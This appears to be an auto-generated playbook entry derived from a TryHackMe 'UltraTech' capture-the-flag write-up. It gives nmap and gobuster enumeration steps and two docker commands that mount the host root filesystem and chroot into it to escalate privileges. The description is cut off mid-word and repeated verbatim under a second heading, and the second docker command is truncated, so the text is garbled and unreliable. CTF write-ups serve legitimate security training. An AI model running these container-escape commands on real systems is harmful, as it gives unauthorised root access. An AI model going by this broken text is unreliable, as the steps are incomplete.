# Ultratech

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2531F57B873A066D`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Ultratech.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Ultratech.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This is a write-up for tryhackme room name UltraTech: https://tryhackme.com/room/ultratech1 Deploy the machine and start basic scan, usually i do two scan; reason is if room have only common ports no need to waste time by scanning all ports. 1. Initial scan for all common ports 2. all port scan nmap -A -oN initial {target_ip} save output always, that is best practice with result you can go through again. when reading questions we can see there are some uncommon ports are ups. for that we need to run all port scan. if you want you can start from 10000 ports. nmap -A -p- -oN allport {target_ip} -T4 when we visit the port 8081 nothing there just some Node.js file running, keep it in mid everything we find in enumeration can be useful later in uncommon port 31331 website is hosted, if there is website you can find directories also next thing you should do is run gobuster or dirbuster Resul

## Concept

This is a write-up for tryhackme room name UltraTech: https://tryhackme.com/room/ultratech1 Deploy the machine and start basic scan, usually i do two scan; reason is if room have only common ports no need to waste time by scanning all ports. 1. Initial scan for all common ports 2. all port scan nmap -A -oN initial {target_ip} save output always, that is best practice with result you can go through again. when reading questions we can see there are some uncommon ports are ups. for that we need to run all port scan. if you want you can start from 10000 ports. nmap -A -p- -oN allport {target_ip} -T4 when we visit the port 8081 nothing there just some Node.js file running, keep it in mid everything we find in enumeration can be useful later in uncommon port 31331 website is hosted, if there is website you can find directories also next thing you should do is run gobuster or dirbuster Resul

## Objective

Reproduce the documented solution for Ultratech and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

nmap, gobuster, file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
docker run -v /:/mnt --rm -it bash chroot /mnt s
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Ultratech.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Ultratech.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
